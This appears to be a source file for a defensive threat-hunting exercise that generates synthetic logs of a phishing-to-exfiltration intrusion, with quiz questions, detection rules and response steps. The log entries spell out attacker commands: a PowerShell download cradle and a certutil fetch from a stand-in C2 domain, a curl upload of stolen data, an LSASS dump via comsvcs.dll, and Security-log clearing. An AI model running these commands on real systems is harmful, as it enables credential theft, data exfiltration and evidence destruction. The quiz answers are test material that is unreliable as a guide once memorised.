/*
 * Case: Overdue Invoice — Halcyon Freight Co.
 * Phishing macro → encoded PowerShell → C2 → LSASS dump → PsExec → exfil.
 *
 * Sources: email, auth, process, dns, network
 */
(function (root) {
  'use strict';
  const HUNT = root.HUNT;
  const { rng, pad, T, eventLog, psEncode } = HUNT.util;

  const DATE = '2026-11-18';
  const ORG = 'Halcyon Freight Co.';

  function build() {
    const { rnd, pick, between } = rng(44871);
    const MAIL = 'halcyonfreight.com';

    const USERS = [
      'a.baker', 'it.admin', 'b.chen', 'c.diaz', 'd.ellis', 'e.foster', 'f.garcia', 'g.hughes',
      'h.ito', 'i.jensen', 'k.lopez', 'l.morgan', 'm.nguyen', 'j.mercer', 'n.owens', 'o.patel',
      'p.quinn', 'r.reyes', 's.shah', 't.turner', 'u.vance', 'v.walsh', 'w.young', 'x.zhao',
    ];
    const WS = USERS.map((user, i) => ({ user, host: 'WS-' + pad(i + 1), ip: '10.10.1.' + (101 + i) }));
    const byUser = Object.fromEntries(WS.map((w) => [w.user, w]));
    const DC = { host: 'SRV-DC01', ip: '10.10.0.10' };
    const FS = { host: 'SRV-FILE01', ip: '10.10.0.20' };
    const BKP = { host: 'SRV-BKP01', ip: '10.10.0.40' };
    const C2 = { domain: 'cdn-update-sync.net', ip: '198.51.100.47' };

    const OFF = 'C:\\Program Files\\Microsoft Office\\root\\Office16\\';
    const CHROME = '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"';

    const log = eventLog();
    const add = log.add;
    const proc = (sec, w, process, parent, cmd, user) =>
      add(sec, 'process', { host: w.host, user: user || w.user, process, parent, cmd, pid: between(1200, 14800) });
    const net = (sec, w, dest_ip, dest_port, process, bytes_out, bytes_in) =>
      add(sec, 'network', {
        host: w.host, src_ip: w.ip, dest_ip, dest_port,
        proto: dest_port === 80 ? 'http' : dest_port === 445 ? 'smb' : 'https',
        process, bytes_out, bytes_in,
      });
    const dns = (sec, w, query, answer) =>
      add(sec, 'dns', { host: w.host, src_ip: w.ip, query, qtype: 'A', answer });
    const auth = (sec, host, user, event_id, logon_type, src_ip, result) =>
      add(sec, 'auth', { host, user, event_id, logon_type, src_ip, result });
    const mail = (sec, sender, recipient, subject, attachment, sender_ip, verdict) =>
      add(sec, 'email', { host: 'MAIL-GW', sender, recipient, subject, attachment, sender_ip, verdict });

    // ---------- benign background ----------
    const SITES = [
      ['outlook.office365.com', '52.96.88.18', 443, 'OUTLOOK.EXE'],
      ['login.microsoftonline.com', '20.190.151.67', 443, 'OUTLOOK.EXE'],
      ['teams.microsoft.com', '52.113.194.132', 443, 'ms-teams.exe'],
      ['halcyon.sharepoint.com', '13.107.136.10', 443, 'chrome.exe'],
      ['www.google.com', '142.250.190.68', 443, 'chrome.exe'],
      ['www.bing.com', '204.79.197.200', 443, 'chrome.exe'],
      ['www.linkedin.com', '13.107.42.14', 443, 'chrome.exe'],
      ['www.ups.com', '23.38.112.40', 443, 'chrome.exe'],
      ['www.fedex.com', '23.205.115.80', 443, 'chrome.exe'],
      ['www.dat.com', '104.18.22.91', 443, 'chrome.exe'],
      ['weather.com', '23.52.81.12', 443, 'chrome.exe'],
      ['www.espn.com', '18.160.41.96', 443, 'chrome.exe'],
      ['update.googleapis.com', '142.250.191.163', 443, 'chrome.exe'],
      ['ctldl.windowsupdate.com', '13.107.4.50', 80, 'svchost.exe'],
      ['ocsp.digicert.com', '192.229.211.108', 80, 'svchost.exe'],
    ];
    const XLSX = ['Q4 Forecast.xlsx', 'Fuel Surcharge Rates.xlsx', 'Driver Schedule.xlsx', 'Carrier Rates 2026.xlsx', 'AP Aging.xlsx'];
    const DOCX = ['Rate Confirmation.docx', 'Meeting Notes.docx', 'Safety Memo.docx', 'BOL Template.docx'];
    const PDFS = ['BOL_88213.pdf', 'POD_55102.pdf', 'Invoice_44790.pdf', 'Lumper Receipt.pdf'];
    const APPS = [
      (u) => ['EXCEL.EXE', 'explorer.exe', `"${OFF}EXCEL.EXE" "C:\\Users\\${u}\\Documents\\${pick(XLSX)}"`],
      (u) => ['WINWORD.EXE', 'explorer.exe', `"${OFF}WINWORD.EXE" /n "C:\\Users\\${u}\\Documents\\${pick(DOCX)}"`],
      (u) => ['Acrobat.exe', 'explorer.exe', `"C:\\Program Files\\Adobe\\Acrobat DC\\Acrobat\\Acrobat.exe" "C:\\Users\\${u}\\Downloads\\${pick(PDFS)}"`],
      () => ['notepad.exe', 'explorer.exe', 'C:\\Windows\\System32\\notepad.exe'],
      () => ['chrome.exe', 'explorer.exe', CHROME + ' --profile-directory=Default'],
      () => ['cmd.exe', 'explorer.exe', 'C:\\Windows\\System32\\cmd.exe'],
      () => ['SnippingTool.exe', 'explorer.exe', 'C:\\Windows\\System32\\SnippingTool.exe'],
    ];

    // Nightly backup service account — legitimate use of svc_backup (red herring)
    auth(T(7, 2, 11), DC.host, 'svc_backup', 4624, 3, BKP.ip, 'success');
    auth(T(7, 2, 14), FS.host, 'svc_backup', 4624, 3, BKP.ip, 'success');
    auth(T(7, 2, 14), FS.host, 'svc_backup', 4672, 3, BKP.ip, 'success');

    const MGMT = new Set();
    while (MGMT.size < 9) MGMT.add(pick(WS));

    WS.forEach((w) => {
      const start = T(7, 45) + between(0, 55 * 60);

      // r.reyes fat-fingers the password every morning (red herring)
      if (w.user === 'r.reyes') {
        for (let k = 0; k < 4; k++) auth(start - 200 + k * 35, w.host, w.user, 4625, 2, '-', 'failure');
      }
      auth(start, w.host, w.user, 4624, 2, '-', 'success');
      auth(start + 1, DC.host, w.user, 4624, 3, w.ip, 'success');
      auth(start + 18, FS.host, w.user, 4624, 3, w.ip, 'success');
      net(start + 18, w, FS.ip, 445, 'System', between(800, 4000), between(2000, 9000));

      proc(start + 4, w, 'explorer.exe', 'userinit.exe', 'C:\\Windows\\explorer.exe');
      proc(start + 25, w, 'OUTLOOK.EXE', 'explorer.exe', `"${OFF}OUTLOOK.EXE"`);
      proc(start + 31, w, 'ms-teams.exe', 'explorer.exe', '"C:\\Program Files\\WindowsApps\\MSTeams\\ms-teams.exe" --system-initiated');
      proc(start + 70, w, 'chrome.exe', 'explorer.exe', CHROME);

      if (MGMT.has(w)) {
        proc(start + between(600, 3000), w, 'powershell.exe', 'CcmExec.exe',
          'powershell.exe -NoProfile -NonInteractive -Command "Get-Service -Name WinDefend,Sense | Select Status"', 'SYSTEM');
      }

      const end = T(16, 45) + between(0, 60 * 60);
      let c = start + 120;
      while (c < end) {
        c += between(80, 560);
        if (c > T(12, 0) && c < T(12, 50) && rnd() < 0.7) continue; // lunch
        if (rnd() < 0.05) {
          net(c, w, FS.ip, 445, 'System', between(2000, 400000), between(2000, 2500000));
          continue;
        }
        const s = pick(SITES);
        dns(c, w, s[0], s[1]);
        net(c + 1, w, s[1], s[2], s[3], between(400, 12000), between(2000, 350000));
        if (rnd() < 0.13) {
          const [p, parent, cmd] = pick(APPS)(w.user);
          proc(c + between(5, 60), w, p, parent, cmd);
        }
      }
    });

    // ---------- email ----------
    const EXT = [
      'billing@northgate-freight.com', 'dispatch@tristatehaulers.com', 'noreply@dat.com',
      'orders@midstate-packaging.com', 'claims@keystoneinsure.com', 'news@freightwire-digest.com',
      'support@samsara-fleet.com', 'accounts@riverbend-logistics.com',
    ];
    const SUBJ = [
      'Load confirmation #20871', 'Updated rate sheet', 'Re: Tomorrow\'s pickup window', 'Weekly safety huddle',
      'POD attached', 'Re: Detention charges', 'Fuel card statement', 'Lunch & learn Thursday',
      'Driver onboarding packet', 'Re: Lane pricing for Q1', 'Claim #CL-3391 update', 'Quick question',
      'Truck 114 maintenance', 'Re: Invoice question', 'Holiday schedule', 'Shipment delayed - weather',
    ];
    const ATT = ['RateSheet_Nov.pdf', 'POD_55102.pdf', 'BOL_88213.pdf', 'Schedule.xlsx', 'Statement_1125.pdf', 'Agenda.docx'];
    for (let i = 0; i < 110; i++) {
      const internal = rnd() < 0.45;
      const sender = internal ? pick(USERS) + '@' + MAIL : pick(EXT);
      mail(between(T(7, 0), T(17, 15)), sender, pick(USERS) + '@' + MAIL, pick(SUBJ),
        rnd() < 0.35 ? pick(ATT) : '-', internal ? '10.10.0.15' : '203.0.113.' + between(10, 60), 'delivered');
    }
    const SPAM = ['You have (3) pending voicemails', 'Mailbox storage full - action required', 'Your package could not be delivered',
      'Final notice: DocuSign pending', 'Payroll update required', 'Congratulations! Claim your reward'];
    SPAM.forEach((s, i) =>
      mail(between(T(7, 0), T(16, 0)), `no-reply@${['secure-docs-share.co', 'halcyon-helpdesk.co', 'parcel-track-info.com'][i % 3]}`,
        pick(USERS) + '@' + MAIL, s, i % 2 ? 'Voicemail_0381.html' : '-', '203.0.113.' + between(120, 200), 'quarantined'));
    // the real vendor, earlier that morning
    mail(T(8, 14, 10), 'billing@northgate-freight.com', 'j.mercer@' + MAIL, 'Invoice #44790 - Net 30',
      'Invoice_44790.pdf', '203.0.113.31', 'delivered');

    // ---------- red herrings ----------
    const admin = byUser['it.admin'];
    proc(T(10, 40, 12), admin, 'powershell.exe', 'explorer.exe',
      'powershell.exe -ExecutionPolicy Bypass -File \\\\SRV-FILE01\\IT\\scripts\\Get-Inventory.ps1');
    net(T(10, 40, 13), admin, FS.ip, 445, 'powershell.exe', 3120, 18442);
    proc(T(10, 41, 2), admin, 'net.exe', 'powershell.exe', 'net.exe use Z: \\\\SRV-FILE01\\IT');

    const mkt = byUser['v.walsh'];
    dns(T(14, 9, 51), mkt, 'www.dropbox.com', '162.125.6.18');
    dns(T(14, 10, 3), mkt, 'content.dropboxapi.com', '162.125.7.14');
    net(T(14, 10, 4), mkt, '162.125.7.14', 443, 'chrome.exe', 431882240, 211904);

    // ---------- the intrusion ----------
    const p0 = byUser['j.mercer'];
    const enc = psEncode("IEX (New-Object Net.WebClient).DownloadString('http://" + C2.domain + "/a.ps1')");

    mail(T(9, 12, 44), 'invoices@northgate-frieght.com', 'j.mercer@' + MAIL,
      'RE: Overdue Invoice #44871 - Final Notice', 'Invoice_44871.docm', '203.0.113.66', 'delivered');

    proc(T(9, 31, 2), p0, 'WINWORD.EXE', 'explorer.exe',
      `"${OFF}WINWORD.EXE" /n "C:\\Users\\j.mercer\\Downloads\\Invoice_44871.docm"`);
    proc(T(9, 31, 19), p0, 'powershell.exe', 'WINWORD.EXE', 'powershell.exe -nop -w hidden -enc ' + enc);
    dns(T(9, 31, 20), p0, C2.domain, C2.ip);
    net(T(9, 31, 21), p0, C2.ip, 80, 'powershell.exe', 412, 48211);
    proc(T(9, 32, 5), p0, 'odupdate.exe', 'powershell.exe', 'C:\\Users\\Public\\odupdate.exe');
    proc(T(9, 33, 40), p0, 'schtasks.exe', 'odupdate.exe',
      'schtasks.exe /create /tn "OneDriveUpdate" /tr "C:\\Users\\Public\\odupdate.exe" /sc onlogon /rl highest /f');

    // C2 beaconing ~every 5 minutes with jitter
    for (let b = T(9, 32, 30); b < T(17, 50); b += 300 + between(-45, 45)) {
      net(b, p0, C2.ip, 443, 'odupdate.exe', between(310, 880), between(190, 640));
    }
    for (let d = T(10, 30); d < T(17, 50); d += 3600 + between(-120, 120)) dns(d, p0, C2.domain, C2.ip);

    // discovery
    proc(T(10, 5, 11), p0, 'cmd.exe', 'odupdate.exe', 'cmd.exe /c whoami /all');
    proc(T(10, 5, 40), p0, 'net.exe', 'cmd.exe', 'net group "Domain Admins" /domain');
    proc(T(10, 6, 2), p0, 'nltest.exe', 'cmd.exe', 'nltest /dclist:halcyon.local');
    proc(T(10, 7, 30), p0, 'net.exe', 'cmd.exe', 'net view \\\\SRV-FILE01');

    // credential access
    proc(T(11, 19, 58), p0, 'cmd.exe', 'odupdate.exe', 'cmd.exe /c tasklist /fi "imagename eq lsass.exe"');
    proc(T(11, 20, 15), p0, 'rundll32.exe', 'cmd.exe',
      'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Users\\Public\\lsass.dmp full');

    // failed attempts, then lateral movement
    for (let k = 0; k < 3; k++) auth(T(11, 38, 4 + k * 9), DC.host, 'administrator', 4625, 3, p0.ip, 'failure');
    net(T(11, 47, 8), p0, FS.ip, 445, 'odupdate.exe', 284112, 9120);
    auth(T(11, 47, 9), FS.host, 'svc_backup', 4624, 3, p0.ip, 'success');
    auth(T(11, 47, 9), FS.host, 'svc_backup', 4672, 3, p0.ip, 'success');
    proc(T(11, 47, 12), FS, 'PSEXESVC.exe', 'services.exe', 'C:\\Windows\\PSEXESVC.exe', 'svc_backup');
    proc(T(11, 47, 14), FS, 'cmd.exe', 'PSEXESVC.exe', 'cmd.exe', 'svc_backup');
    proc(T(11, 52, 40), FS, 'cmd.exe', 'PSEXESVC.exe', 'cmd.exe /c dir D:\\Shares /s /b', 'svc_backup');

    // staging + exfiltration
    proc(T(13, 4, 51), FS, 'certutil.exe', 'cmd.exe',
      'certutil.exe -urlcache -f http://' + C2.domain + '/7z.exe C:\\ProgramData\\7z.exe', 'svc_backup');
    net(T(13, 4, 52), FS, C2.ip, 80, 'certutil.exe', 388, 598211);
    proc(T(13, 5, 33), FS, '7z.exe', 'cmd.exe',
      'C:\\ProgramData\\7z.exe a -mx1 -pH4lcy0n! C:\\ProgramData\\bk.7z D:\\Shares\\Finance\\*', 'svc_backup');
    proc(T(13, 22, 5), FS, 'curl.exe', 'cmd.exe',
      'curl.exe -k -T C:\\ProgramData\\bk.7z https://' + C2.ip + '/upload', 'svc_backup');
    net(T(13, 22, 8), FS, C2.ip, 443, 'curl.exe', 1874329600, 52310);

    // anti-forensics
    proc(T(13, 41, 2), FS, 'cmd.exe', 'PSEXESVC.exe', 'cmd.exe /c del C:\\ProgramData\\bk.7z C:\\ProgramData\\7z.exe', 'svc_backup');
    proc(T(13, 41, 20), FS, 'wevtutil.exe', 'cmd.exe', 'wevtutil.exe cl Security', 'svc_backup');

    return log.finish();
  }

  HUNT.registerCase({
    id: 'HFC-2026-1118',
    slug: 'overdue-invoice',
    title: 'Overdue Invoice',
    org: ORG,
    DATE,
    difficulty: 'Intermediate',
    est: '45–60 min',
    tagline: 'A fake vendor invoice turns into a full network intrusion. Follow it from the inbox to the file server.',
    learn: [
      'Spot Office apps spawning shells (process trees)',
      'Decode PowerShell -enc payloads',
      'Recognise C2 beaconing by timing',
      'Detect LSASS credential dumping',
      'Trace PsExec lateral movement',
      'Separate real exfiltration from a noisy upload',
    ],
    sources: ['email', 'auth', 'process', 'dns', 'network'],
    briefing:
      'Wednesday, 4:55 PM. The firewall team flagged an unusually large outbound transfer from the file server SRV-FILE01 earlier this afternoon. ' +
      'Leadership wants answers before end of day: how did the attacker get in, what did they do, and what left the building? ' +
      'You have one day of email, auth, process (EDR), DNS and network logs. Hunt through them and answer the questions.',
    placeholder: 'source=process parent=WINWORD.EXE   |   press / to focus',
    examples: [
      ['source=email | stats count by verdict', 'How much mail got through vs. quarantined?'],
      ['source=auth result=failure', 'Failed logons: brute force, or just typos?'],
      ['source=process | rare process', 'Rare processes are often the interesting ones.'],
      ['source=network | stats sum(bytes_out) by host | sort -sum(bytes_out)', 'Who sent the most data out?'],
      ['source=dns | top query 15', 'Most common DNS lookups. What doesn\'t belong?'],
    ],
    fields: {
      email: 'sender, recipient, subject, attachment, sender_ip, verdict',
      auth: 'host, user, event_id (4624 ok · 4625 fail · 4672 admin), logon_type (2 local · 3 network), src_ip, result',
      process: 'host, user, process, parent, cmd, pid',
      dns: 'host, src_ip, query, answer',
      network: 'host, src_ip, dest_ip, dest_port, proto, process, bytes_out, bytes_in',
    },
    build,
    QUESTIONS: [
      {
        id: 'q1', title: 'Initial access', norm: 'user', hash: 'e927e7c5',
        prompt: 'A malicious email got past the mail filter. Which user received it? (username)',
        hint: 'Look at delivered emails that had attachments: source=email verdict=delivered attachment!=- . Macro-enabled Office files (.docm, .xlsm) are a red flag.',
        mitre: 'T1566.001 · Spearphishing Attachment',
        explain: 'The lure came from northgate-frieght.com, a typosquat of the real vendor northgate-freight.com, which had emailed the same user a genuine invoice earlier that morning.',
      },
      {
        id: 'q2', title: 'The lure', norm: 'file', hash: '4dd75bbb',
        prompt: 'What was the malicious attachment\'s filename?',
        hint: 'Same email. Compare it to the legitimate invoice from the real vendor. What file type is different?',
        mitre: 'T1566.001 · Spearphishing Attachment',
        explain: 'A .docm is a Word document that can carry macros. Real invoices almost never need them.',
      },
      {
        id: 'q3', title: 'Patient zero', norm: 'host', hash: '9efa8a63',
        prompt: 'Which host was patient zero? (hostname)',
        hint: 'Find where the attachment was opened, or look for Office spawning a shell: source=process parent=WINWORD.EXE',
        mitre: 'T1204.002 · User Execution: Malicious File',
        explain: 'Word (WINWORD.EXE) launched powershell.exe. Office apps should almost never spawn shells.',
      },
      {
        id: 'q4', title: 'Stage two', norm: 'domain', hash: '5063417e',
        prompt: 'The macro ran an encoded PowerShell command. What domain did it download its payload from?',
        hint: 'Copy the long string after -enc from the powershell.exe command line and paste it into the Decoder tab.',
        mitre: 'T1059.001 · PowerShell',
        explain: '-enc takes Base64-encoded UTF-16LE. Decoded, it is a classic IEX (New-Object Net.WebClient).DownloadString(...) cradle.',
      },
      {
        id: 'q5', title: 'Command & control', norm: 'ip', hash: 'fdbdb143',
        prompt: 'What IP address is the attacker\'s command-and-control (C2) server?',
        hint: 'Resolve the domain in DNS logs, then confirm with network traffic: source=network host=<patient zero> | stats count by dest_ip, process',
        mitre: 'T1071.001 · Application Layer Protocol: Web',
        explain: 'odupdate.exe connected to this IP roughly every 5 minutes all day. Small, regular, jittered connections are typical beaconing.',
      },
      {
        id: 'q6', title: 'Persistence', norm: 'task', hash: 'd7b2f789',
        prompt: 'The attacker made sure the implant survives a reboot. What is the name of the scheduled task?',
        hint: 'source=process process=schtasks.exe and read the /tn argument.',
        mitre: 'T1053.005 · Scheduled Task',
        explain: 'It is named to look like a OneDrive updater, but it points at C:\\Users\\Public\\odupdate.exe and runs at logon with highest privileges.',
      },
      {
        id: 'q7', title: 'Credential theft', norm: 'proc', hash: 'c410473d',
        prompt: 'Credentials were stolen by dumping a process\'s memory to disk. Which process?',
        hint: 'Search for rundll32.exe on patient zero. comsvcs.dll has a MiniDump export that attackers abuse. Which Windows process holds logged-on credentials?',
        mitre: 'T1003.001 · OS Credential Dumping: LSASS Memory',
        explain: 'The attacker first looked up its PID with tasklist, then dumped it with comsvcs.dll MiniDump. This is a "living off the land" technique with no hacking tools on disk.',
      },
      {
        id: 'q8', title: 'Lateral movement', norm: 'user', hash: '4c374463',
        prompt: 'Which account did the attacker use to move to another machine?',
        hint: 'Look for successful network logons (logon_type=3) coming from patient zero\'s IP address into a server: source=auth src_ip=<ip>',
        mitre: 'T1021.002 · SMB/Windows Admin Shares (PsExec)',
        explain: 'svc_backup normally logs in only from SRV-BKP01 (10.10.0.40). Here it logged in from a finance workstation, followed by PSEXESVC.exe on the file server.',
      },
      {
        id: 'q9', title: 'Staging', norm: 'file', hash: '6f0ba023',
        prompt: 'Data was compressed before it left. What was the archive file called?',
        hint: 'Check process activity on the server the attacker moved to. Archivers such as 7z.exe or rar.exe are common.',
        mitre: 'T1560.001 · Archive Collected Data: Archive via Utility',
        explain: 'The Finance share was packed into a password-protected 7-Zip archive using a 7z.exe pulled down with certutil.',
      },
      {
        id: 'q10', title: 'Exfiltration', norm: 'time', hash: '60eb55ad',
        prompt: 'At what time did the exfiltration begin? (HH:MM)',
        hint: 'source=network | sort -bytes_out | head 10. Watch out: not every big upload is malicious.',
        mitre: 'T1041 · Exfiltration Over C2 Channel',
        explain: 'About 1.7 GB went to the C2 IP via curl. The 412 MB Dropbox upload from Marketing was a decoy. Then the attacker deleted the archive and cleared the Security log (T1070.001).',
      },
    ],
    DETECTIONS: [
      {
        id: 'd1', title: 'Office spawning a shell',
        prompt: 'Write a rule that flags Word launching PowerShell or another shell.',
        hint: 'source=process with a parent filter. What should WINWORD.EXE almost never start?',
        truth: (e) => e.source === 'process' && e.parent === 'WINWORD.EXE' && e.process === 'powershell.exe',
        iocs: ['ws-14', 'j.mercer', 'invoice_44871', 'cdn-update-sync', '-enc'],
        example: 'source=process parent=WINWORD.EXE',
        explain: 'Office apps launching powershell, cmd, wscript or mshta is one of the highest-value endpoint alerts there is, and it works no matter what the lure document is called.',
      },
      {
        id: 'd2', title: 'LSASS dump via comsvcs',
        prompt: 'Write a rule that catches credential dumping with the comsvcs.dll MiniDump trick.',
        hint: 'Match the command line with wildcards around the parts that never change.',
        truth: (e) => e.source === 'process' && /comsvcs/i.test(e.cmd || ''),
        iocs: ['lsass.dmp', 'ws-14', 'j.mercer', 'users\\public', ' 712 '],
        example: 'source=process cmd="*comsvcs*MiniDump*"',
        explain: 'The dump path and PID change every time; "comsvcs" plus "MiniDump" does not. Legitimate software has almost no reason to call it.',
      },
      {
        id: 'd3', title: 'C2 beaconing',
        prompt: 'Write a rule that finds a host talking to the same destination far more often than normal.',
        hint: 'Count connections per host and destination, then keep only the pairs above a high threshold: | stats count by host, dest_ip | search count>=50',
        truth: (e) => e.source === 'network' && e.host === 'WS-14' && e.dest_ip === '198.51.100.47',
        ignore: (e) => e.dest_ip === '198.51.100.47',
        iocs: ['198.51.100.47', 'cdn-update-sync', 'odupdate', 'ws-14'],
        example: 'source=network | stats count by host, dest_ip | search count>=50',
        explain: 'Volume per host and destination pair finds beacons to infrastructure you have never seen before. Real tools add jitter and timing analysis, but this is the core idea.',
      },
    ],
    REPORT_FACTS: [
      { label: 'Names patient zero (user or host)', any: ['j.mercer', 'ws-14'] },
      { label: 'Explains the initial access', any: ['docm', 'macro', 'phish'] },
      { label: 'Includes the C2 address or domain', any: ['198.51.100.47', 'cdn-update-sync'] },
      { label: 'Describes the lateral movement', any: ['svc_backup', 'psexec', 'srv-file01'] },
      { label: 'Describes the data theft', any: ['exfil', 'bk.7z', '1.7 gb', 'finance'] },
    ],
    CHAIN: [
      ['09:12', 'Typosquatted vendor email delivers Invoice_44871.docm to j.mercer', 'q1'],
      ['09:31', 'Macro on WS-14 launches encoded PowerShell, pulls stage two from cdn-update-sync.net', 'q4'],
      ['09:32', 'odupdate.exe implant starts beaconing to 198.51.100.47 every ~5 min', 'q5'],
      ['09:33', 'Scheduled task "OneDriveUpdate" created for persistence', 'q6'],
      ['10:05', 'Discovery: whoami, Domain Admins, DC list, file server shares', null, 'T1087 · T1482 · T1135'],
      ['11:20', 'LSASS dumped with comsvcs.dll MiniDump', 'q7'],
      ['11:47', 'svc_backup used to PsExec into SRV-FILE01', 'q8'],
      ['13:05', 'Finance share archived to bk.7z', 'q9'],
      ['13:22', '~1.7 GB exfiltrated to the C2 server via curl', 'q10'],
      ['13:41', 'Archive deleted and Security log cleared', null, 'T1070.001 · Clear Windows Event Logs'],
    ],
    response: [
      'Isolate WS-14 and SRV-FILE01; block cdn-update-sync.net and 198.51.100.47 at the firewall and DNS.',
      'Reset j.mercer and svc_backup credentials (plus any account cached on WS-14); review svc_backup\'s rights.',
      'Remove the OneDriveUpdate task and C:\\Users\\Public\\odupdate.exe; hunt for the same IOCs across all hosts.',
      'Block macros in files from the internet; alert on Office spawning shells and on rundll32 + comsvcs.dll.',
      'Engage legal: Finance data left the network. Breach notification may apply.',
    ],
  });
})(typeof window !== 'undefined' ? window : globalThis);
